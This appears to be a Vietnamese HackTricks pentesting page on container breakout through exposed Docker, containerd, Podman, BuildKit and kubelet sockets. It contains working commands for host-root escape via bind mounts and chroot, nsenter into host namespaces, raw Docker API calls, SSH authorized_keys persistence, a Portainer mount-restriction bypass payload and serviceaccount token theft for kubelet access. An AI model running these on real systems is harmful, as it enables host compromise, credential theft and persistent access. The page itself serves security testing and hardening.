# <span class="translation-source-anchor" id="runtime-api-and-daemon-exposure"></span>API runtime và việc phơi bày daemon

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Tổng quan

Nhiều vụ xâm nhập container ngoài thực tế hoàn toàn không bắt đầu bằng việc thoát khỏi namespace. Chúng bắt đầu bằng quyền truy cập vào mặt phẳng điều khiển runtime. Nếu một workload có thể giao tiếp với `dockerd`, `containerd`, CRI-O, Podman hoặc kubelet thông qua socket Unix được gắn vào hoặc trình nghe TCP được phơi bày, kẻ tấn công có thể yêu cầu tạo một container mới với nhiều đặc quyền hơn, gắn hệ thống tệp của máy chủ, tham gia các namespace của máy chủ hoặc lấy thông tin nhạy cảm của nút. Trong những trường hợp đó, API runtime mới là ranh giới bảo mật thực sự, và xâm phạm API này về chức năng gần như tương đương với xâm phạm máy chủ.

Đó là lý do việc phơi bày socket runtime cần được ghi nhận riêng, tách biệt với các biện pháp bảo vệ kernel. Một container có seccomp, capability và biện pháp cô lập MAC thông thường vẫn có thể chỉ cách việc xâm phạm máy chủ một lệnh gọi API nếu `/var/run/docker.sock` hoặc `/run/containerd/containerd.sock` được gắn bên trong nó. Cơ chế cô lập kernel của container hiện tại có thể vẫn hoạt động đúng như thiết kế, trong khi mặt phẳng quản lý runtime vẫn bị phơi bày hoàn toàn.

## <span class="translation-source-anchor" id="daemon-access-models"></span>Các mô hình truy cập daemon

Theo truyền thống, Docker Engine phơi bày API có đặc quyền thông qua socket Unix cục bộ tại `unix:///var/run/docker.sock`. Trong quá khứ, API này cũng được phơi bày từ xa thông qua các trình nghe TCP như `tcp://0.0.0.0:2375` hoặc trình nghe được bảo vệ bằng TLS trên cổng `2376`. Việc phơi bày daemon từ xa mà không có TLS mạnh và xác thực máy khách về thực chất biến API Docker thành một giao diện root từ xa.

containerd, CRI-O, Podman và kubelet cũng phơi bày các bề mặt có mức độ ảnh hưởng cao tương tự. Tên gọi và quy trình có thể khác nhau, nhưng nguyên lý thì không. Nếu giao diện cho phép người gọi tạo workload, gắn đường dẫn máy chủ, lấy thông tin xác thực hoặc thay đổi container đang chạy, thì đó là một kênh quản lý có đặc quyền và cần được xử lý tương ứng.

Giao diện web quản lý container có thể phơi bày cùng ranh giới bảo mật này mà không cần cấp cho tài khoản cục bộ quyền truy cập trực tiếp vào socket. Ví dụ, [sự cố #493 của Portainer](https://github.com/portainer/portainer/issues/493) ghi nhận lỗ hổng đặt lại mật khẩu quản trị viên không cần xác thực trong một bản dựng cũ 1.11.1. Chỉ xem giao diện người dùng có thể truy cập cục bộ là một đầu mối cần kiểm tra: hãy xác nhận bản dựng đã cài đặt và cách thức xác thực, quyền kiểm soát thực tế của quản trị viên, cũng như liệu endpoint được quản lý có thể tạo container với một bind mount máy chủ có quyền ghi hay không. [Tài liệu Portainer](https://docs.portainer.io/admin/environments/add/docker/socket) cho biết việc quản lý dựa trên socket cần quyền truy cập vào socket Docker; endpoint chạy rootless hoặc bị hạn chế sẽ làm thay đổi mức độ ảnh hưởng đến máy chủ. Không suy ra có lỗ hổng xác thực hoặc quyền truy cập root trên máy chủ chỉ từ tên tiến trình, cổng hay chuỗi phiên bản.

Các đường dẫn cục bộ phổ biến cần kiểm tra gồm:

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/var/run/kubelet.sock
/run/buildkit/buildkitd.sock
/run/firecracker-containerd.sock
```

Các hệ thống cũ hơn hoặc chuyên biệt hơn cũng có thể phơi bày những endpoint như `dockershim.sock`, `frakti.sock` hoặc `rktlet.sock`. Những endpoint này ít phổ biến hơn trong môi trường hiện đại, nhưng nếu gặp thì cần thận trọng tương tự vì chúng là bề mặt điều khiển runtime, không phải socket ứng dụng thông thường.

### <span class="translation-source-anchor" id="validate-equivalent-docker-api-mount-forms-at-the-management-proxy"></span>Xác thực các dạng mount tương đương của Docker API tại proxy quản lý

Giao diện quản lý có thể cho phép tạo container nhưng cấm gắn kết bind từ máy chủ. Cả chuỗi `HostConfig.Binds` lẫn đối tượng `HostConfig.Mounts` đều có thể yêu cầu gắn kết bind thông qua Docker API. Proxy tạo container của Portainer kiểm tra `Binds` nhưng bỏ sót các mục `Mounts` có `Type: "bind"`. Người dùng đã xác thực không phải quản trị viên nhưng có quyền tạo container có thể dùng trường thay thế này bất chấp hạn chế gắn kết bind.<sup>[[3]](#references)[[4]](#references)</sup> Đoạn nội dung yêu cầu liên quan là:<sup>[[3]](#references)</sup>

```json
{
  "HostConfig": {
    "Mounts": [{"Type": "bind", "Source": "/host/path", "Target": "/mnt/host"}]
  }
}
```

Nếu proxy bị ảnh hưởng chấp nhận yêu cầu, daemon sẽ gắn kết nguồn bằng chính quyền của nó; gắn kết ở chế độ đọc-ghi có thể làm lộ tệp máy chủ cho container. Đây là lỗ hổng kiểm soát quyền ủy quyền của proxy, không phải truy cập Docker daemon khi chưa xác thực. Khi đánh giá hạn chế gắn kết bind của proxy, hãy kiểm tra cả hai dạng API.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="secure-remote-access"></span>Truy cập từ xa an toàn

Nếu daemon phải được cung cấp qua mạng bên ngoài socket cục bộ, kết nối cần được bảo vệ bằng TLS và tốt nhất là xác thực hai chiều để daemon xác minh máy khách, đồng thời máy khách xác minh daemon. Thói quen cũ là mở Docker daemon qua HTTP thuần cho tiện lợi là một trong những sai lầm nguy hiểm nhất trong quản trị container, bởi bề mặt API đủ mạnh để trực tiếp tạo container có đặc quyền.

Mẫu cấu hình Docker trước đây trông như sau:

```bash
DOCKER_OPTS="-H unix:///var/run/docker.sock -H tcp://192.168.56.101:2376"
sudo service docker restart
```

Trên các máy chủ dùng systemd, giao tiếp với daemon cũng có thể xuất hiện dưới dạng `fd://`, nghĩa là tiến trình kế thừa một socket đã được systemd mở sẵn thay vì tự trực tiếp liên kết với socket đó. Điều quan trọng cần rút ra không phải là cú pháp chính xác mà là hệ quả bảo mật. Ngay khi daemon lắng nghe qua một phương thức nào đó ngoài socket cục bộ được giới hạn quyền chặt chẽ, bảo mật tầng truyền tải và xác thực máy khách trở thành yêu cầu bắt buộc, không còn là biện pháp tăng cường tùy chọn.

## <span class="translation-source-anchor" id="abuse"></span>Khai thác

Nếu có socket của runtime, hãy xác định đó là socket nào, có ứng dụng khách tương thích hay không, và có thể truy cập qua HTTP thuần hoặc gRPC hay không:

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
ss -xl | grep -E 'docker|containerd|crio|podman|kubelet' 2>/dev/null
docker -H unix:///var/run/docker.sock version 2>/dev/null
podman --url unix:///run/podman/podman.sock info 2>/dev/null
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io ps 2>/dev/null
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps 2>/dev/null
crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps 2>/dev/null
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers 2>/dev/null
```

Các lệnh này hữu ích vì giúp phân biệt đường dẫn không còn hoạt động, socket đã được gắn nhưng không thể truy cập và API đặc quyền đang hoạt động. Nếu ứng dụng khách kết nối thành công, câu hỏi tiếp theo là liệu API có thể khởi chạy container mới với gắn kết bind từ máy chủ hoặc chia sẻ namespace của máy chủ hay không.

### <span class="translation-source-anchor" id="when-no-client-is-installed"></span>Khi không cài đặt ứng dụng khách

Việc không có `docker`, `podman` hoặc CLI thân thiện nào khác không có nghĩa là socket an toàn. Docker Engine giao tiếp qua HTTP trên Unix socket, còn Podman cung cấp cả API tương thích với Docker lẫn API gốc Libpod thông qua `podman system service`. Điều đó có nghĩa là một môi trường tối giản chỉ có `curl` vẫn có thể đủ để điều khiển daemon:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock http://localhost/v1.54/images/json
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["id"],"HostConfig":{"Binds":["/:/host"]}}' \
  -X POST http://localhost/v1.54/containers/create

curl --unix-socket /run/podman/podman.sock http://d/_ping
curl --unix-socket /run/podman/podman.sock http://d/v1.40.0/images/json
```

Đối với việc thực thi mã PHP bị giới hạn bởi `open_basedir`, [kết nối Unix socket vẫn là một hướng riêng](../../../network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/#unix-sockets-outside-open_basedir) nếu tiến trình PHP có quyền ở cấp hệ điều hành để kết nối.

Điều này quan trọng trong quá trình khai thác sau xâm nhập, vì đôi khi người phòng thủ gỡ bỏ các tệp nhị phân ứng dụng khách thường dùng nhưng vẫn để socket quản lý được gắn vào. Trên máy chủ Podman, hãy nhớ rằng đường dẫn có giá trị cao khác nhau giữa triển khai chạy bằng quyền root và không cần quyền root: `unix:///run/podman/podman.sock` dành cho các phiên bản dịch vụ chạy bằng quyền root và `unix://$XDG_RUNTIME_DIR/podman/podman.sock` dành cho phiên bản không cần quyền root.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-root"></span>Ví dụ đầy đủ: Từ Docker Socket đến quyền root trên máy chủ

Nếu có thể truy cập `docker.sock`, cách thoát sandbox kinh điển là khởi chạy một container mới, gắn hệ thống tệp gốc của máy chủ vào đó rồi `chroot` vào bên trong:

```bash
docker -H unix:///var/run/docker.sock images
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu:24.04 chroot /host /bin/bash
```

Cách này cho phép thực thi trực tiếp với quyền root trên máy chủ thông qua Docker daemon. Tác động không chỉ giới hạn ở việc đọc tệp. Sau khi vào container mới, kẻ tấn công có thể sửa đổi tệp trên máy chủ, thu thập thông tin xác thực, cài cắm cơ chế duy trì quyền truy cập hoặc khởi chạy thêm các workload có đặc quyền.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-namespaces"></span>Ví dụ đầy đủ: Từ Docker Socket đến các namespace của máy chủ

Nếu muốn vào namespace thay vì chỉ truy cập hệ thống tệp:

```bash
docker -H unix:///var/run/docker.sock run --rm -it --pid=host --privileged ubuntu:24.04 bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

Cách này tiếp cận máy chủ bằng cách yêu cầu runtime tạo một container mới, công khai rõ ràng các namespace của máy chủ, thay vì khai thác container hiện tại.

### <span class="translation-source-anchor" id="docker-socket-persistence-pattern"></span>Mô hình duy trì quyền truy cập qua Docker Socket

Có thể dùng quyền kiểm soát runtime để duy trì quyền truy cập thay vì chỉ mở một shell dùng một lần. Mô hình chung là tạo một container phụ trợ có gắn kết vào máy chủ, ghi thông tin truy cập được ủy quyền hoặc móc khởi động vào hệ thống tệp máy chủ đã gắn kết, rồi xác minh rằng máy chủ sử dụng chúng.

Ví dụ minh họa:

```bash
docker -H unix:///var/run/docker.sock run -d --name helper -v /:/host ubuntu:24.04 sleep infinity
docker -H unix:///var/run/docker.sock exec helper sh -c 'mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh'
docker -H unix:///var/run/docker.sock cp ./id_ed25519.pub helper:/tmp/key.pub
docker -H unix:///var/run/docker.sock exec helper sh -c 'cat /tmp/key.pub >>/host/root/.ssh/authorized_keys'
```

Tùy điều người vận hành muốn chứng minh, có thể áp dụng cách tương tự cho các đơn vị systemd, đoạn cấu hình cron, tệp khởi động ứng dụng hoặc khóa SSH. Điểm mấu chốt là thay đổi để duy trì quyền truy cập được thực hiện thông qua quyền hạn ở cấp hệ thống tệp máy chủ của runtime daemon, chứ không phải nhờ có thêm đặc quyền trong container ban đầu.

### <span class="translation-source-anchor" id="raw-docker-api-helper-pivot"></span>Chuyển hướng qua trình trợ giúp API Docker thô

Khi không có Docker CLI, có thể thực hiện cùng quy trình dùng container trợ giúp gắn kết vào máy chủ qua HTTP trên Unix socket. Quy trình chung gồm: xác nhận API, tạo container trợ giúp với bind mount tới máy chủ, khởi chạy container, tạo một phiên bản exec rồi khởi chạy phiên bản exec đó.

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["sleep","3600"],"HostConfig":{"Binds":["/:/host:rw"]}}' \
  -X POST http://localhost/v1.54/containers/create?name=helper
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.54/containers/helper/start
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","id"]}' \
  -X POST http://localhost/v1.54/containers/helper/exec
```

Yêu cầu cuối cùng `/exec/<id>/start` phụ thuộc vào exec ID được trả về, nhưng vấn đề bảo mật không phụ thuộc vào chi tiết JSON cụ thể: chỉ cần truy cập API thô của Docker daemon chạy với quyền root là đã đủ để yêu cầu một workload trợ giúp có đặc quyền cao hơn.

### <span class="translation-source-anchor" id="full-example-containerd-socket"></span>Ví dụ đầy đủ: containerd Socket

Socket `containerd` được gắn vào thường cũng nguy hiểm tương tự:<sup>[[1]](#references)</sup>

```bash
ctr --address /run/containerd/containerd.sock images pull docker.io/library/busybox:latest
ctr --address /run/containerd/containerd.sock run --tty --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/busybox:latest host /bin/sh
chroot /host /bin/sh
```

Nếu có ứng dụng khách giống Docker hơn, `nerdctl` có thể tiện hơn `ctr` vì cung cấp các cờ quen thuộc như `--privileged`, `--pid=host` và `-v`:

```bash
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io run --rm -it \
  --privileged --pid=host -v /:/host docker.io/library/alpine:latest sh
chroot /host /bin/sh
```

Tác động một lần nữa là máy chủ bị xâm phạm. Ngay cả khi không có công cụ chuyên biệt cho Docker, một API runtime khác vẫn có thể cung cấp quyền quản trị tương tự. Trên các nút Kubernetes, `crictl` cũng có thể đủ để trinh sát và tương tác với container vì nó giao tiếp trực tiếp với điểm cuối CRI.

### <span class="translation-source-anchor" id="buildkit-socket"></span>Socket BuildKit

`buildkitd` rất dễ bị bỏ qua vì người ta thường nghĩ nó "chỉ là phần phụ trợ để build", nhưng daemon này vẫn là một mặt phẳng điều khiển có đặc quyền. Có thể kẻ tấn công sẽ lợi dụng `buildkitd.sock` có thể truy cập để chạy các bước build tùy ý, kiểm tra các khả năng của worker, sử dụng các ngữ cảnh cục bộ từ môi trường đã bị xâm phạm, và yêu cầu các quyền nguy hiểm như `network.host` hoặc `security.insecure` nếu daemon được cấu hình cho phép.

Các tương tác ban đầu hữu ích gồm:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers
buildctl --addr unix:///run/buildkit/buildkitd.sock du
```

Nếu daemon chấp nhận yêu cầu build, hãy kiểm tra xem có thể dùng các quyền không an toàn hay không:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock build \
  --frontend dockerfile.v0 \
  --local context=. \
  --local dockerfile=. \
  --allow network.host \
  --allow security.insecure \
  --output type=local,dest=/tmp/buildkit-out
```

Tác động cụ thể tùy thuộc vào cấu hình daemon, nhưng dịch vụ BuildKit chạy với quyền root và cho phép các quyền rộng rãi không phải là tiện ích vô hại dành cho nhà phát triển. Hãy xem đây là một bề mặt quản trị có giá trị cao khác, nhất là trên các trình chạy CI và nút build dùng chung.

### <span class="translation-source-anchor" id="kubelet-api-over-tcp"></span>API Kubelet qua TCP

Kubelet không phải là runtime container, nhưng vẫn thuộc mặt phẳng quản lý nút và thường nằm trong phạm vi thảo luận về ranh giới tin cậy. Nếu cổng bảo mật của kubelet `10250` có thể truy cập được từ workload, hoặc thông tin xác thực của nút, kubeconfig hay quyền proxy bị lộ, kẻ tấn công có thể liệt kê các Pod, truy xuất nhật ký, hoặc thực thi lệnh trong các container trên nút mà không cần đi qua đường dẫn kiểm soát admission của máy chủ API Kubernetes.

Hãy bắt đầu bằng các bước dò tìm đơn giản:

```bash
curl -sk https://127.0.0.1:10250/pods
curl -sk https://127.0.0.1:10250/runningpods/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://127.0.0.1:10250/pods
```

Nếu kubelet hoặc đường dẫn proxy của máy chủ API cho phép `exec`, một ứng dụng khách hỗ trợ WebSocket có thể biến quyền đó thành khả năng thực thi mã trong các container khác trên nút. Đây cũng là lý do `nodes/proxy` chỉ có quyền `get` vẫn nguy hiểm hơn vẻ bề ngoài: yêu cầu vẫn có thể tới các endpoint kubelet thực thi lệnh, và những tương tác trực tiếp với kubelet này không xuất hiện trong nhật ký kiểm tra Kubernetes thông thường.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Kiểm tra

Mục tiêu của các bước kiểm tra này là xác định liệu container có thể truy cập bất kỳ mặt phẳng quản lý nào vốn phải nằm ngoài ranh giới tin cậy hay không.

```bash
mount | grep -E '/var/run|/run|docker.sock|containerd.sock|crio.sock|podman.sock|kubelet.sock'
ss -lntp 2>/dev/null | grep -E ':2375|:2376'
env | grep -E 'DOCKER_HOST|CONTAINERD_ADDRESS|CRI_CONFIG_FILE|BUILDKIT_HOST|XDG_RUNTIME_DIR'
find /run /var/run -maxdepth 3 \( -name 'buildkitd.sock' -o -name 'podman.sock' \) 2>/dev/null
```

Những điểm đáng chú ý ở đây:

- Socket runtime được gắn vào thường là một phương tiện quản trị trực tiếp, chứ không chỉ đơn thuần làm lộ thông tin.
- Trình nghe TCP trên `2375` không có TLS cần được xem là tình trạng có thể dẫn đến xâm phạm từ xa.
- Các biến môi trường như `DOCKER_HOST` thường cho thấy workload được thiết kế có chủ đích để giao tiếp với runtime của máy chủ.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Cấu hình mặc định của runtime

| Runtime / nền tảng | Trạng thái mặc định | Hành vi mặc định | Các cách làm suy yếu phổ biến theo cách thủ công |
| --- | --- | --- | --- |
| Docker Engine | Mặc định dùng socket Unix cục bộ | `dockerd` lắng nghe trên socket cục bộ và daemon thường chạy với quyền root | gắn `/var/run/docker.sock`, để lộ `tcp://...:2375`, TLS yếu hoặc không có TLS trên `2376` |
| Podman | Mặc định dùng CLI không cần daemon | Không cần daemon đặc quyền chạy lâu dài cho các hoạt động sử dụng cục bộ thông thường; các socket API vẫn có thể được mở khi bật `podman system service` | mở `podman.sock`, chạy dịch vụ trên diện rộng, sử dụng API với quyền root |
| containerd | Socket cục bộ có đặc quyền | API quản trị được cung cấp qua socket cục bộ và thường được các công cụ cấp cao hơn sử dụng | gắn kết `containerd.sock`, cấp quyền truy cập rộng cho `ctr` hoặc `nerdctl`, để lộ các namespace đặc quyền |
| CRI-O | Socket cục bộ có đặc quyền | Điểm cuối CRI dành cho các thành phần đáng tin cậy chạy cục bộ trên node | gắn kết `crio.sock`, để lộ điểm cuối CRI cho các workload không đáng tin cậy |
| kubelet Kubernetes | API quản lý cục bộ trên node | Không nên để các Pod có thể truy cập kubelet trên diện rộng; tùy thuộc vào cấu hình xác thực và phân quyền, quyền truy cập có thể làm lộ trạng thái Pod, thông tin xác thực và các chức năng thực thi | gắn kết socket hoặc chứng chỉ kubelet, cấu hình xác thực kubelet yếu, dùng mạng host cùng điểm cuối kubelet có thể truy cập được |



## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Khai thác socket containerd phần 1](https://thegreycorner.com/2025/02/12/containerd-socket-exploitation-part-1.html)
- [2] [Rủi ro vượt qua API Server của Kubernetes](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
- [3] [Khuyến cáo bảo mật Portainer - Vượt qua hạn chế bind-mount qua HostConfig.Mounts](https://github.com/portainer/portainer/security/advisories/GHSA-7fw3-x4r2-g7wc)
- [4] [Securelist - Bảo mật ảo hóa: Các vụ ransomware nhắm vào ESXi và Proxmox](https://securelist.com/virtualization-security-esxi-and-proxmox-ransomware-cases/121819)
